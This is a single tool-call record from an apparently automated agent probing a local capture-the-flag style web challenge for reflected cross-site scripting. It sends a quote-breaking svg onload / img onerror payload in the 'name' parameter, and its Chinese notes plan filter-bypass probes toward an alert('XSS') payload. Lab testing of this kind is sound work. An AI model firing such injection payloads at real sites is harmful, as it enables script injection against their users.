# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 

## Params

```json
{"@action":"directly_call_tool","directly_call_expectations":"~3s, 若全部字符被过滤则改用事件属性/编码绕过探针","directly_call_identifier":"probe_attr_syntax_filter","directly_call_tool_name":"batch_do_http_request","directly_call_tool_params":{"base-url":"http://127.0.0.1:32863","concurrent":3,"https":"no","max-body-size":8192,"method":"GET","paths":"/page","query-params":"name=\"'\"\u003e\u003csvg onload=xssprobe9\u003e\u003cimg src=x onerror=xssprobe9\u003e","redirect-times":3,"timeout":10},"evidence":"## 注入点确认\n- 主体: /page?name= 参数 (Dalgona - Circle 椪糖关卡, Werkzeug/1.0.1 Python/2.7.18)\n- 动作: GET /page?name=xssprobe12345\n- 观测: 探针值原样回显到 HTML body 中 input 标签之后（响应含 `\u003e xssprobe12345\u003e`），响应头 X-XSS-Protection: 0\n- 控制含义: name 参数为反射型注入点，`\u003c` 可能被过滤（value 未出现在 input 属性中，被追加到标签后），上下文为 HTML body，需进一步确认 \u003c \u003e \" ' 的过滤规则以构造 alert('XSS') payload","next_movements":[{"content":"依据过滤规则构造 alert('XSS') payload 并用 use_browser 真实执行验证","id":"construct_alert_payload","op":"add"}],"server_name":""}
```

